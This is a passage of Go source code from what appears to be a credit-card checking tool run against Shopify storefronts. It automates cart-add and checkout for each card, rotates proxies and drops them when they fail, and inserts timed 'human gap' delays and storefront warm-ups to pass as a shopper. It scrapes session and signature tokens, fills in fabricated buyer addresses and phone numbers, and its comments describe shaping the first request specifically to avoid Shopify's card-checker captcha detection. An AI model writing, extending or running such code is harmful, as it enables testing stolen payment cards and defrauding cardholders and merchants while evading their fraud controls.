				if e3 == nil && cStatus == 200 {
					return true, cStatus, nil
				}
				return false, cStatus, fmt.Errorf("rate limited (HTTP %d)", cStatus)
			}
			// Attempt 2: JSON body
			varIDInt := 0
			fmt.Sscanf(vid2, "%d", &varIDInt)
			jsonCD, _ := json.Marshal(map[string]interface{}{
				"items": []interface{}{map[string]interface{}{"id": varIDInt, "quantity": 1}},
			})
			cr2, _ := fhttp.NewRequest("POST", cartURL2, bytes.NewReader(jsonCD))
			setCartHeaders(cr2, "application/json")
			cr2 = cr2.WithContext(ctx)
			cResp2, cErr2 := c.Do(cr2)
			if cResp2 != nil {
				cStatus = cResp2.StatusCode
				io.Copy(io.Discard, cResp2.Body)
				cResp2.Body.Close()
			}
			return cErr2 == nil && cStatus == 200, cStatus, cErr2
		}

		// Pre-cart jitter: breaks thundering-herd from parallel goroutines hitting Shopify simultaneously.
		if !opsSleepCtx(ctx, time.Duration(rand.Intn(150)+50)*time.Millisecond) {
			return false, 0, ctx.Err()
		}
		ok, st, err := tryOnce(vid)
		if !ok && st == 422 {
			// 422 can mean:
			//  a) proxy IP is flagged - try same variant without proxy
			//  b) variant OOS / removed - re-fetch a fresh product
			// Try (a) first: re-attempt without proxy - sleep to avoid instant re-hit
			if !opsSleepCtx(ctx, time.Duration(rand.Intn(200)+100)*time.Millisecond) {
				return ok, st, ctx.Err()
			}
			if clientNP2, npErr := newFallbackClient(ua.TLS, jar, 7); npErr == nil {
				cOld := c
				c = clientNP2
				ok2, st2, err2 := tryOnce(vid)
				if ok2 {
					// keep the no-proxy client for the rest of the flow
					client = clientNP2
					return ok2, st2, err2
				}
				c = cOld // restore original client
				// Try (b): fresh variant
				freshProd, ferr := fetchProductsWith(ctx, ourl, "", ua, acceptLang, jar)
				if ferr == nil && freshProd != nil && freshProd.VariantID != "" && freshProd.VariantID != vid {
					c = clientNP2
					ok3, st3, err3 := tryOnce(freshProd.VariantID)
					if ok3 {
						variantID = freshProd.VariantID
						requiresShipping = freshProd.RequiresShipping
						client = clientNP2
					}
					return ok3, st3, err3
				}
				_ = st2
				_ = err2
			} else {
				// fallback: just try fresh variant with original client
				freshProd, ferr := fetchProductsWith(ctx, ourl, proxyStr, ua, acceptLang, jar)
				if ferr == nil && freshProd != nil && freshProd.VariantID != "" && freshProd.VariantID != vid {
					ok2, st2, err2 := tryOnce(freshProd.VariantID)
					if ok2 {
						variantID = freshProd.VariantID
						requiresShipping = freshProd.RequiresShipping
					}
					return ok2, st2, err2
				}
			}
		}
		return ok, st, err
	}

	// - Step 2a: storefront warm-up (once per card) -
	// Land on the storefront, then open the product page, then add to cart -
	// the order a shopper takes, on the same client/jar/UA. Only pages the
	// run has not loaded yet are fetched (warmupDoc tracks them; the 429
	// cold-cart path shares that tracker). Dwell stays ~300-680 ms so the
	// card budget barely moves.
	if envEnabled("STOREFRONT_WARMUP", true) {
		homeURL := ourl + "/"
		if warmupDoc(client, homeURL, "") {
			time.Sleep(time.Duration(150+rand.Intn(180)) * time.Millisecond)
			if cartProductURL != "" && warmupDoc(client, cartProductURL, homeURL) {
				time.Sleep(time.Duration(150+rand.Intn(200)) * time.Millisecond)
			}
		}
	}

	cartOK, cartStatus, cartErr := doCartAdd(client, variantID)
	if !cartOK && proxyURL != "" && ctx.Err() == nil {
		// Retry without proxy
		markProxyBadIfFault(proxyURL, cartErr)
		clientNP, npErr := newFallbackClient(ua.TLS, jar, 7)
		if npErr == nil {
			cartOK, cartStatus, cartErr = doCartAdd(clientNP, variantID)
			if cartOK {
				client = clientNP // use the no-proxy client going forward
			}
		}
	}
	if !cartOK {
		if ctx.Err() != nil {
			return opsAbortResult(ctx, gateway, totalPrice, currency)
		}
		errMsg := "Cart add failed"
		if cartErr != nil {
			errMsg = "Cart add error: " + cartErr.Error()
		} else if cartStatus > 0 {
			errMsg = fmt.Sprintf("Cart add HTTP %d", cartStatus)
		}
		return CheckResult{Success: false, Response: errMsg, Gateway: gateway, Price: totalPrice, Currency: currency}
	}

	// Human gap: time between the cart/add.js response and clicking "Checkout".
	// A spent budget skips the gap and is caught by the checkout stage below.
	opsSleepCtx(ctx, time.Duration(100+rand.Intn(200))*time.Millisecond)

	// No new stage on a spent budget.
	if ctx.Err() != nil {
		return opsAbortResult(ctx, gateway, totalPrice, currency)
	}

	checkoutEndpoint := ourl + "/checkout/"
	chkReq, _ := fhttp.NewRequest("POST", checkoutEndpoint, nil)
	chkReq.Header = fhttp.Header{
		"accept":                    []string{"text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7"},
		"accept-language":           []string{acceptLang},
		"cache-control":             []string{"max-age=0"},
		"content-type":              []string{"application/x-www-form-urlencoded"},
		"origin":                    []string{ourl},
		"referer":                   []string{ourl + "/cart"},
		"upgrade-insecure-requests": []string{"1"},
		"sec-fetch-dest":            []string{"document"},
		"sec-fetch-mode":            []string{"navigate"},
		"sec-fetch-site":            []string{"same-origin"},
		"sec-fetch-user":            []string{"?1"},
		fhttp.HeaderOrderKey:        orderNav,
	}
	applyUA(chkReq.Header, ua)
	chkReq = chkReq.WithContext(ctx)
	checkoutResp, err := client.Do(chkReq)
	if err != nil {
		if ctx.Err() != nil {
			return opsAbortResult(ctx, gateway, totalPrice, currency)
		}
		// Retry checkout without proxy (mirrors cart retry)
		if proxyURL != "" {
			markProxyBadIfFault(proxyURL, err)
			clientNPco, npcoErr := newFallbackClient(ua.TLS, jar, 7)
			if npcoErr == nil {
				chkReq2, _ := fhttp.NewRequest("POST", checkoutEndpoint, nil)
				chkReq2.Header = chkReq.Header
				chkReq2 = chkReq2.WithContext(ctx)
				if co2, err2 := clientNPco.Do(chkReq2); err2 == nil {
					checkoutResp = co2
					client = clientNPco
					err = nil
				} else if ctx.Err() != nil {
					return opsAbortResult(ctx, gateway, totalPrice, currency)
				}
			}
		}
		if err != nil {
			return CheckResult{Success: false, Response: "Checkout error: " + err.Error(), Gateway: gateway, Price: totalPrice, Currency: currency}
		}
	}
	defer checkoutResp.Body.Close()
	checkoutBody, _ := io.ReadAll(checkoutResp.Body)
	text := string(checkoutBody)

	// Final URL after redirects
	checkoutFinalURL := checkoutEndpoint
	if checkoutResp.Request != nil && checkoutResp.Request.URL != nil {
		checkoutFinalURL = checkoutResp.Request.URL.String()
	}

	if strings.Contains(strings.ToLower(checkoutFinalURL), "login") {
		return CheckResult{Success: false, Response: "Site requires login!", Gateway: gateway, Price: totalPrice, Currency: currency}
	}
	// Shopify shows this error page when the checkout session cannot be established.
	// Retryable - will pick a fresh site on next attempt.
	if strings.Contains(strings.ToLower(text), "we couldn't complete your") ||
		strings.Contains(strings.ToLower(text), "we couldn't complete") ||
		strings.Contains(strings.ToLower(text), "we could not complete") {
		return CheckResult{Success: false, Response: "Checkout: We couldn't complete", Gateway: gateway, Price: totalPrice, Currency: currency}
	}

	sst := checkoutResp.Header.Get("X-Checkout-One-Session-Token")
	if sst == "" {
		sst = checkoutResp.Header.Get("x-checkout-one-session-token")
	}
	if sst == "" {
		sst = extractBetween(text, `name="serialized-sessionToken" content="&quot;`, `&quot;`)
	}
	if sst == "" {
		sst = extractBetween(text, `name="serialized-sessionToken" content="`, `"`)
	}
	if sst == "" {
		sst = extractBetween(text, `"serializedSessionToken":"`, `"`)
	}
	if sst == "" {
		sst = extractBetween(text, `data-session-token="`, `"`)
	}
	if sst == "" {
		sst = extractBetween(text, `"sessionToken":"`, `"`)
	}
	if sst == "" {
		sst = extractBetween(text, "sessionToken&quot;:&quot;", "&quot;")
	}
	if sst == "" {
		sst = extractBetween(text, `"token":"`, `"`)
	}
	if sst == "" {
		// Shopify sometimes puts it in a JSON blob as checkoutToken
		sst = extractBetween(text, `"checkoutToken":"`, `"`)
	}
	if sst == "" {
		// Try query param pattern from the checkout URL itself
		if u, uerr := url.Parse(checkoutFinalURL); uerr == nil {
			if t := u.Query().Get("token"); t != "" {
				sst = t
			}
		}
	}

	// A proxy that returns a checkout page without a token is usually serving
	// a challenge/empty page. Mark it bad and retry the checkout DIRECT once
	// before spending another site + the rest of the card budget.
	if sst == "" && proxyURL != "" {
		// A checkout page without a token is usually a store-side challenge
		// (login/captcha), not a dead proxy: do not poison the proxy here.
		if directClient, derr := newFallbackClient(ua.TLS, jar, 7); derr == nil {
			req2, _ := fhttp.NewRequest("POST", checkoutEndpoint, nil)
			req2.Header = chkReq.Header
			req2 = req2.WithContext(ctx)
			if co2, err2 := directClient.Do(req2); err2 == nil {
				body2, _ := io.ReadAll(co2.Body)
				co2.Body.Close()
				text2 := string(body2)
				final2 := checkoutEndpoint
				if co2.Request != nil && co2.Request.URL != nil {
					final2 = co2.Request.URL.String()
				}
				if sst2 := extractCheckoutSST(co2, text2, final2); sst2 != "" {
					log.Printf("[checkout] proxy had no session token - DIRECT retry succeeded site=%s", parseHostname(ourl))
					checkoutResp = co2
					text = text2
					checkoutFinalURL = final2
					sst = sst2
					client = directClient
					proxyURL = ""
					proxyStr = ""
				} else {
					log.Printf("[checkout] DIRECT retry also had no session token site=%s final=%s", parseHostname(ourl), final2)
				}
			}
		}
	}

	// Checkout token: extract from /checkouts/cn/<token> URL pattern first.
	// This is the BASE token - the submit stage derives a fresh attempt
	// token from it for every attempt (genAttemptToken), because Shopify
	// invalidates the (checkoutToken, attemptToken) pair once a submit
	// times out.
	checkoutToken := ""
	if m := regexp.MustCompile(`/checkouts/cn/([^/?]+)`).FindStringSubmatch(checkoutFinalURL); len(m) > 1 {
		checkoutToken = m[1]
	}
	if checkoutToken == "" {
		parts := strings.Split(strings.Split(checkoutFinalURL, "?")[0], "/")
		if len(parts) > 0 {
			checkoutToken = parts[len(parts)-1]
		}
	}

	queueToken := extractBetween(text, `"queueToken":"`, `"`)
	if queueToken == "" {
		queueToken = extractBetween(text, "queueToken&quot;:&quot;", "&quot;")
	}
	stableID := extractBetween(text, `"stableId":"`, `"`)
	if stableID == "" {
		stableID = extractBetween(text, "stableId&quot;:&quot;", "&quot;")
	}
	if stableID == "" {
		stableID = "1"
	}

	merch := extractBetween(text, "ProductVariantMerchandise/", "&quot;")
	if merch == "" {
		merch = extractBetween(text, "ProductVariantMerchandise/", `&q`)
	}
	if merch == "" {
		merch = extractBetween(text, `"merchandiseId":"gid://shopify/ProductVariantMerchandise/`, `"`)
	}
	if merch == "" {
		merch = variantID
	}

	// currency detection
	if c := extractBetween(text, "currencyCode&quot;:&quot;", "&quot;"); c != "" {
		currency = c
	} else if c := extractBetween(text, `"currencyCode":"`, `"`); c != "" {
		currency = c
	}
	// The presentment currency wins over the money-object currency code:
	// on an international store the prices are quoted in the store
	// currency while the buyer presents another one.
	// Only the explicit presentment currency is used here - the generic
	// currency scan would pick an arbitrary currencyCode out of the
	// checkout HTML.
	if c := negotiationPresentmentCurrency(text); c != "" {
		currency = c
	}

	// Switch address based on currency
	if cc2, ok := currencyToCountry[strings.ToUpper(currency)]; ok {
		addr = pickAddrByCountry(cc2)
	}

	subtotal := extractBetween(text, `"subtotalBeforeTaxesAndShipping":{"value":{"amount":"`, `"`)
	if subtotal == "" {
		subtotal = extractBetween(text, "subtotalBeforeTaxesAndShipping&quot;:{&quot;value&quot;:{&quot;amount&quot;:&quot;", "&quot;")
	}
	if subtotal == "" {
		subtotal = prod.Price
	}
	if subtotal == "" {
		subtotal = "0.01"
	}

	// Build ID + source token + ident sig
	unescaped := strings.NewReplacer("&quot;", `"`, "&amp;", "&", "&#39;", "'").Replace(text)
	buildID := ""
	if m := regexp.MustCompile(`"commitSha"\s*:\s*"([a-f0-9]{40})"`).FindStringSubmatch(unescaped); len(m) > 1 {
		buildID = m[1]
	}
	sourceToken := extractBetween(text, `name="serialized-sourceToken" content="`, `"`)
	// - identSig: 4 fallback patterns matching Python's ex_ident_sig -
	identSig := extractBetween(text, "checkoutCardsinkCallerIdentificationSignature&quot;:&quot;", "&quot;")
	if identSig == "" {
		// Pattern 2: short prefix on entity-decoded HTML (fastest, confirmed)
		identSig = extractBetween(unescaped, `CardsinkCallerIdentificationSignature":"`, `"`)
	}
	if identSig == "" {
		// Pattern 3: full prefix on entity-decoded HTML
		identSig = extractBetween(unescaped, `checkoutCardsinkCallerIdentificationSignature":"`, `"`)
	}
	if identSig == "" {
		// Pattern 4: regex on unescaped HTML
		if m := regexp.MustCompile(`[Cc]ardsink[Cc]aller[Ii]dentification[Ss]ignature[":\s]+([A-Za-z0-9+/=_\-.]+)`).FindStringSubmatch(unescaped); len(m) > 1 {
			identSig = m[1]
		}
	}
	// - vaultURL: extract from HTML (hostedFieldsUrl pattern) -
	vaultURL := ""
	{
		dec := unescaped
		// Pattern 1: direct /sessions URL already in HTML
		if m := regexp.MustCompile(`(https://[a-z0-9._-]*(?:shopifycs|shopifyinc)\.[a-z.]+/sessions)`).FindStringSubmatch(dec); len(m) > 1 {
			vaultURL = m[1]
		}
		if vaultURL == "" {
			// Pattern 2: hostedFieldsUrl -> strip path -> + /sessions
			if m := regexp.MustCompile(`"hostedFields[Uu]rl"\s*:\s*"(https://[^/"]+[^"]*?)"`).FindStringSubmatch(dec); len(m) > 1 {
				if pu, perr := url.Parse(m[1]); perr == nil {
					vaultURL = pu.Scheme + "://" + pu.Host + "/sessions"
				}
			}
		}
	}
	// - vaultDomain: extract from HTML for payment_session_scope -
	vaultDomain := ""
	{
		dec := unescaped
		// Pattern: "hostedFieldsUrl":"...","domain":"<value>"
		if m := regexp.MustCompile(`"hostedFields[Uu]rl"\s*:\s*"[^"]+"\s*,\s*"domain"\s*:\s*"([^"]+)"`).FindStringSubmatch(dec); len(m) > 1 {
			vaultDomain = m[1]
		}
		if vaultDomain == "" {
			// Fallback: any "domain" near shopify PCI URL
			if m := regexp.MustCompile(`shopify(?:inc|cs)[^"]*"[^"]*"domain"\s*:\s*"([^"]+)"`).FindStringSubmatch(dec); len(m) > 1 {
				vaultDomain = m[1]
			}
		}
	}

	if sst == "" {
		return CheckResult{Success: false, Response: "Failed to get session token", Gateway: gateway, Price: totalPrice, Currency: currency}
	}

	// Build checkout-specific headers
	gqlHeaders := map[string]string{
		"user-agent":                   ua.UA,
		"accept":                       "application/json, text/plain, */*",
		"accept-language":              acceptLang,
		"content-type":                 "application/json",
		"origin":                       ourl,
		"referer":                      checkoutFinalURL,
		"shopify-checkout-client":      "checkout-web/1.0",
		"shopify-checkout-source":      fmt.Sprintf(`id="%s", type="cn"`, checkoutToken),
		"x-checkout-one-session-token": sst,
		"sec-fetch-dest":               "empty",
		"sec-fetch-mode":               "cors",
		"sec-fetch-site":               "same-origin",
	}
	if gqlHeaders["referer"] == "" {
		// The checkout page is the real referer for the checkout-web GraphQL
		// calls; the site root is only used when the final URL was not
		// recorded.
		gqlHeaders["referer"] = ourl + "/"
	}
	if ua.ChUA != "" {
		gqlHeaders["sec-ch-ua"] = ua.ChUA
		gqlHeaders["sec-ch-ua-mobile"] = ua.ChMobile
		gqlHeaders["sec-ch-ua-platform"] = ua.ChPlatform
	}
	applyUAHeadersMap(gqlHeaders, ua)
	if buildID != "" {
		gqlHeaders["x-checkout-web-build-id"] = buildID
		gqlHeaders["x-checkout-web-deploy-stage"] = "production"
		gqlHeaders["x-checkout-web-server-handling"] = "fast"
		gqlHeaders["x-checkout-web-server-rendering"] = "yes"
	}
	if sourceToken != "" {
		gqlHeaders["x-checkout-web-source-id"] = sourceToken
	}

	gqlURL := fmt.Sprintf("https://%s/checkouts/unstable/graphql", parseHostname(ourl))

	// - First-Proposal identity shape (A/B via env) -
	// Most captcha blocks fire on the very FIRST Proposal. The real checkout
	// client sends that one from a cold session: no email, an EMPTY
	// marketingConsent list and a country-level partial address (capture in
	// CHECKOUT_REPORT.md -2; shp.py 3403-3419 - unconditionally opting a fresh
	// session into marketing is a card-checker signature Shopify's risk model
	// correlates with captcha). The identity is revealed on the delivery
	// Proposal, exactly like a shopper who types their address after the
	// first quote.
	//
	//   FIRST_PROPOSAL_MINIMAL=0        always send the full identity (old
	//                                   behaviour, A/B control arm)
	//   FIRST_PROPOSAL_ADDRESS=partial  street-level fields blank, zone and
	//                                   postal kept so the first rate quote
	//                                   still resolves (default)
	//                        =empty    exactly the captured client: country
	//                                   code only
	//                        =full     precise address on every proposal
	firstProposalMinimal := envEnabled("FIRST_PROPOSAL_MINIMAL", true)
	proposalAddrMode := envChoice("FIRST_PROPOSAL_ADDRESS", "partial", "partial", "empty", "full")
	// proposalIdentityMinimal is true only while the payload carries the cold
	// session shape; revealProposalIdentity flips it after the first Proposal.
	proposalIdentityMinimal := firstProposalMinimal

	// proposalAddressIsReduced reports whether the destination goes out in the
	// reduced shape (no street, no name).
	proposalAddressIsReduced := func() bool {
		return proposalIdentityMinimal && proposalAddrMode != "full"
	}

	// proposalBuyerIdentity builds the buyerIdentity term. The cold shape has
	// no email/emailChanged at all (the field is omitted, not empty) and an
	// empty marketingConsent list.
	proposalBuyerIdentity := func(full bool) map[string]interface{} {
		bi := map[string]interface{}{
			"customer":          map[string]interface{}{"presentmentCurrency": currency, "countryCode": addr.CountryCode},
			"phoneCountryCode":  addr.CountryCode,
			"marketingConsent":  []interface{}{},
			"shopPayOptInPhone": map[string]interface{}{"countryCode": addr.CountryCode},
			"rememberMe":        false,
		}
		if full {
			bi["email"] = email
			bi["emailChanged"] = false
			bi["marketingConsent"] = []interface{}{map[string]interface{}{
				"email": map[string]interface{}{"value": email},
			}}
		}
		return bi
	}

	// Build delivery payload
	buildDeliveryLines := func(shipping bool) interface{} {
		if !shipping {
			return []interface{}{}
		}
		// Destination: a cold session has not typed an address yet, so only
		// the country is known. "partial" keeps the zone/postal pair (they are
		// what the seller needs to quote a rate, and a country-level quote is
		// not comparable) while dropping the house number, city and name.
		var destination map[string]interface{}
		switch {
		case proposalAddressIsReduced() && proposalAddrMode == "empty":
			destination = map[string]interface{}{"partialStreetAddress": map[string]interface{}{
				"address1": "", "city": "", "countryCode": addr.CountryCode,
				"lastName": "", "phone": "", "oneTimeUse": false,
			}}
		case proposalAddressIsReduced():
			destination = map[string]interface{}{"partialStreetAddress": map[string]interface{}{
				"address1": "", "address2": "", "city": "",
				"countryCode": addr.CountryCode, "postalCode": addr.PostalCode,
				"firstName": "", "lastName": "",
				"zoneCode": addr.ZoneCode, "phone": "",
				"oneTimeUse": false,
			}}
		default:
			destination = map[string]interface{}{"partialStreetAddress": map[string]interface{}{
				"address1": addr.Address1, "address2": "", "city": addr.City,
				"countryCode": addr.CountryCode, "postalCode": addr.PostalCode,
				"firstName": firstName, "lastName": lastName,
				"zoneCode": addr.ZoneCode, "phone": addr.Phone,
			}}
		}
		return []interface{}{map[string]interface{}{
			"destination": destination,
			"selectedDeliveryStrategy": map[string]interface{}{
				"deliveryStrategyMatchingConditions": map[string]interface{}{
					"estimatedTimeInTransit": map[string]interface{}{"any": true},
					"shipments":              map[string]interface{}{"any": true},
				},
				"options": map[string]interface{}{},
			},
			"targetMerchandiseLines": map[string]interface{}{"any": true},
			"deliveryMethodTypes":    []string{"SHIPPING"},
			"expectedTotalPrice":     map[string]interface{}{"any": true},
			"destinationChanged":     true,
		}}
	}

	noDeliveryReq := []interface{}{}
	if !requiresShipping {
		noDeliveryReq = []interface{}{map[string]interface{}{"stableId": stableID}}
	}

	merchandiseLines := []interface{}{map[string]interface{}{
		"stableId": stableID,
		"merchandise": map[string]interface{}{
			"productVariantReference": map[string]interface{}{
				"id":                fmt.Sprintf("gid://shopify/ProductVariantMerchandise/%s", merch),
				"variantId":         fmt.Sprintf("gid://shopify/ProductVariant/%s", variantID),
				"properties":        []interface{}{},
				"sellingPlanId":     nil,
				"sellingPlanDigest": nil,
			},
		},
		"quantity":             map[string]interface{}{"items": map[string]interface{}{"value": 1}},
		"expectedTotalPrice":   map[string]interface{}{"any": true}, // avoid MERCHANDISE_EXPECTED_PRICE_MISMATCH
		"lineComponentsSource": nil,
		"lineComponents":       []interface{}{},
	}}

	// Taxes-included flag: a UK/EU VAT-inclusive store embeds the tax in
	// the merchandise price. Proposing the tax as an extra term to such a
	// store makes it answer TAX_NEW_TAX_MUST_BE_ACCEPTED forever, because
	// the flag mismatch itself is the error - not the tax amount.
	taxesIncluded := geoExTaxesIncluded(text)

	proposalVars := map[string]interface{}{
		"sessionInput": map[string]interface{}{"sessionToken": sst},
		"queueToken":   queueToken,
		"discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
		"delivery": map[string]interface{}{
			"deliveryLines":                 buildDeliveryLines(requiresShipping),
			"noDeliveryRequired":            noDeliveryReq,
			"useProgressiveRates":           false,
			"prefetchShippingRatesStrategy": nil,
			"supportsSplitShipping":         true,
		},
		"deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
		"merchandise":          map[string]interface{}{"merchandiseLines": merchandiseLines},
		"payment": map[string]interface{}{
			"totalAmount":  map[string]interface{}{"any": true},
			"paymentLines": []interface{}{},
			"billingAddress": map[string]interface{}{"streetAddress": map[string]interface{}{
				"address1": "", "city": "", "countryCode": addr.CountryCode,
				"lastName": "", "zoneCode": addr.ZoneCode, "phone": "",
			}},
		},
		"buyerIdentity":         proposalBuyerIdentity(!proposalIdentityMinimal),
		"tip":                   map[string]interface{}{"tipLines": []interface{}{}},
		"taxes":                 negotiationTaxesTerm("0", currency, taxesIncluded),
		"note":                  map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
		"localizationExtension": map[string]interface{}{"fields": []interface{}{}},
		"nonNegotiableTerms":    nil,
		"scriptFingerprint": map[string]interface{}{
			"signature": nil, "signatureUuid": nil,
			"lineItemScriptChanges": []interface{}{}, "paymentScriptChanges": []interface{}{},
			"shippingScriptChanges": []interface{}{},
		},
		"optionalDuties":           map[string]interface{}{"buyerRefusesDuties": false},
		"transformerFingerprintV2": nil,
	}

	proposalBody := map[string]interface{}{
		"query":         queryProposalShipping,
		"variables":     proposalVars,
		"operationName": "Proposal",
	}

	// - Negotiation-stage state, shared by the proposal retry loop -
	var respText string
	var sellerProp map[string]interface{}
	var paymentIdentifier string
	var checkpointData string
	var runningTotal = "0.00"
	var taxAmount = "0"
	var shippingAmount = "0"
	var bestShipping = ""
	var deliveryStrategy string
	var delivRespText string

	// Rebuild the country / address dependent parts of the proposal payload.
	// Called after the address or the presentment currency changed.
	applyProposalIdentity := func() {
		if dl, ok := proposalVars["delivery"].(map[string]interface{}); ok {
			dl["deliveryLines"] = buildDeliveryLines(requiresShipping)
		}
		if bi, ok := proposalVars["buyerIdentity"].(map[string]interface{}); ok {
			if cust, ok := bi["customer"].(map[string]interface{}); ok {
				cust["countryCode"] = addr.CountryCode
				cust["presentmentCurrency"] = currency
			}
			bi["phoneCountryCode"] = addr.CountryCode
			if spo, ok := bi["shopPayOptInPhone"].(map[string]interface{}); ok {
				spo["countryCode"] = addr.CountryCode
			}
		}
		if pay, ok := proposalVars["payment"].(map[string]interface{}); ok {
			if ba, ok := pay["billingAddress"].(map[string]interface{}); ok {
				if sa, ok := ba["streetAddress"].(map[string]interface{}); ok {
					sa["countryCode"] = addr.CountryCode
					sa["zoneCode"] = addr.ZoneCode
				}
			}
		}
		if taxes, ok := proposalVars["taxes"].(map[string]interface{}); ok {
			negotiationSetTaxes(taxes, taxAmount, currency, taxesIncluded)
		}
	}

	// revealProposalIdentity switches the payload from the cold-session shape
	// to the full buyer identity. It runs once, right after the first Proposal
	// has been sent, so the delivery Proposal (and every retry or submit after
	// it) carries the identity a shopper would have typed in by then.
	revealProposalIdentity := func() {
		if !proposalIdentityMinimal {
			return
		}
		proposalIdentityMinimal = false
		proposalVars["buyerIdentity"] = proposalBuyerIdentity(true)
		if dl, ok := proposalVars["delivery"].(map[string]interface{}); ok {
			dl["deliveryLines"] = buildDeliveryLines(requiresShipping)
		}
	}

	// triedCurrencies holds every presentment currency already proposed. The
	// first entry of ne.Available is frequently the currency that was just
	// rejected - Shopify lists the set the shop supports, not the set that is
	// still open - so a "currency not supported" fix has to pick one that has
	// not been presented (and rejected) yet.
	triedCurrencies := map[string]bool{strings.ToUpper(strings.TrimSpace(currency)): true}

	// negotiationWaitBudget bounds the total time the negotiate stage may
	// spend waiting on recoverable states (a term still being computed, a
	// throttle). Those waits are charged against one budget and stop once it
	// is spent: together with negotiationMaxProposalAttempts this keeps the
	// stage well inside the 50s card deadline (and its 25s soft half), so a
	// store that never settles cannot stall the card.
	negotiationWaitBudget := 12 * time.Second
	var negotiationWaited time.Duration

	// negotiationWait sleeps for d when the wait budget can still pay for it.
	// Returns false when the budget is spent - the caller then surfaces the
	// raw negotiate code instead of issuing another proposal.
	// The wait is bounded by the card budget too: a cancelled card stops
	// waiting and the next ctx check unwinds the run.
	negotiationWait := func(d time.Duration) bool {
		if d <= 0 {
			return true
		}
		if negotiationWaited+d > negotiationWaitBudget {
			return false
		}
		negotiationWaited += d
		return opsSleepCtx(ctx, d)
	}

	// Apply a fixable negotiation error. Returns false when the error
	// cannot be repaired (no presentment currency left to switch to).
	applyNegotiationFix := func(ne negotiationError) bool {
		switch ne.Action {
		case actCurrency:
			// Every currency already presented is a dead end: re-proposing
			// the same one repeats the identical rejection, and cycling back
			// to it would burn the attempt budget on a known failure.
			next := ""
			for _, av := range ne.Available {
				c := strings.ToUpper(strings.TrimSpace(av))
				if c == "" || triedCurrencies[c] {
					continue
				}
				next = c
				break
			}
			if next == "" {
				// Empty / exhausted Available list: no bounded fix exists, so
				// the caller surfaces the raw code instead of parsing a body
				// that carries no proposal.
				return false
			}
			currency = next
			triedCurrencies[currency] = true
			if cc, ok := geoCurrencyToCountry[currency]; ok && cc != addr.CountryCode {
				addr = pickAddrByCountry(cc)
			}
			// Tax / shipping / total of the old currency are void.
			runningTotal = "0.00"
			taxAmount = "0"
			shippingAmount = "0"
			totalPrice = "0.00"
		case actPostal:
			// Wrong postal format: re-pick the address for the SAME
			// country - the store delivers here, only the format of
			// the postal code is malformed.
			addr = pickAddrByCountry(addr.CountryCode)
		case actZone:
			// The store does not deliver to this zone: fall back to
			// the country of the currency ("US" when unchanged).
			addr = pickAddrByCountry(geoFallbackCountryAvoiding(currency, addr.CountryCode))
		case actPhone:
			// Phone format wrong for this country: take a fresh
			// number for the current country.
			if ph := negotiationPhoneForCountry(addr.CountryCode); ph != "" {
				addr.Phone = ph
			}
		default:
			return false
		}
		applyProposalIdentity()
		return true
	}

	// - Recoverable negotiate states -
	// None of these codes is a verdict: the seller is still computing a term
	// (WAITING_PENDING_TERMS), its own accumulated total did not match the one
	// it quoted (PAYMENTS_UNACCEPTABLE_PAYMENT_AMOUNT), or the delivery line
	// it just quoted went stale (DELIVERY_STRATEGY_CONDITIONS_NOT_SATISFIED /
	// DELIVERY_DELIVERY_LINE_DETAIL_CHANGED). Ending the check on any of them
	// abandons a checkout the seller itself completes on the next proposal.
	// Port of the retry conditions of the Python propose loop (shp.py
	// 5614-5655).
	const (
		neRecoverNone     = ""
		neRecoverPending  = "pending_terms"
		neRecoverAmount   = "payment_amount"
		neRecoverDelivery = "delivery_changed"
	)

	// negotiationRecoverable classifies the recoverable codes of a proposal
	// response and returns the raw code that decided it (for the terminal
	// result when the budgets are spent). Pending terms dominate: while a
	// term is unsettled every other amount on the response is partial, so no
	// term may be mutated from it.
	negotiationRecoverable := func(errs []negotiationError) (string, string) {
		pendingCode, amountCode, deliveryCode := "", "", ""
		for _, ne := range errs {
			switch normalizeStatusCode(ne.Code) {
			case "WAITING_PENDING_TERMS":
				if pendingCode == "" {
					pendingCode = ne.Code
				}
			case "PAYMENTS_UNACCEPTABLE_PAYMENT_AMOUNT":
				if amountCode == "" {
					amountCode = ne.Code
				}
			case "PAYMENTS_TERMS_CHANGED", "DELIVERY_STRATEGY_CONDITIONS_NOT_SATISFIED",
				"DELIVERY_DELIVERY_LINE_DETAIL_CHANGED":
				if deliveryCode == "" {
					deliveryCode = ne.Code
				}
			}
		}
		switch {
		case pendingCode != "":
			return neRecoverPending, pendingCode
		case amountCode != "":
			return neRecoverAmount, amountCode
		case deliveryCode != "":
			return neRecoverDelivery, deliveryCode
		}
		return neRecoverNone, ""
	}

	// prepareRecoverableNegotiation prepares one re-proposal for a recoverable
	// state and waits for it. Returns false when the wait budget cannot pay
	// for the wait, i.e. the caller must give up on this store.
	prepareRecoverableNegotiation := func(action, body string) bool {
		// A queue token is single use: always adopt the one this response
		// carries before re-proposing.
		if qt := extractBetween(body, `"queueToken":"`, `"`); qt != "" {
			queueToken = qt
			proposalVars["queueToken"] = queueToken
		}
		switch action {
		case neRecoverPending:
			// No term mutation: the values on a pending response are partial.
			// Honour the seller's own poll hint instead of guessing a delay.
			return negotiationWait(pollDelay(body))
		case neRecoverAmount:
			// Re-read the seller's combined tax+duty total from this response
			// and propose that. submitSellerTaxAmount returns "" while a
			// tax/duty term is PendingTerms, so a half-computed total never
			// replaces the last settled one.
			if v := submitSellerTaxAmount(body); v != "" {
				taxAmount = v
			}
			return negotiationWait(pollRetryDelay)
		case neRecoverDelivery:
			// The delivery handle this response quoted is already stale for
			// the lock / submit step: drop it so the next proposal fetches a
			// genuinely fresh strategy instead of reusing a handle that would
			// fail identically.
			deliveryStrategy = ""
			return negotiationWait(pollRetryDelay)
		}
		return true
	}

	// negotiationThrottleDelay reads the pollAfter hint of a Throttled
	// negotiate result. The hint is milliseconds like every other poll hint,
	// and it is clamped into [pollMinDelay, pollMaxDelay] either way, so a
	// seconds-valued or absurd value can neither stall the card nor turn the
	// retry into a burst of back-to-back proposals.
	negotiationThrottleDelay := func(result map[string]interface{}) time.Duration {
		d := pollRetryDelay
		if v, ok := result["pollAfter"].(float64); ok && v > 0 {
			d = time.Duration(v * float64(time.Millisecond))
		} else if s := geoNavString(result, "pollAfter"); s != "" {
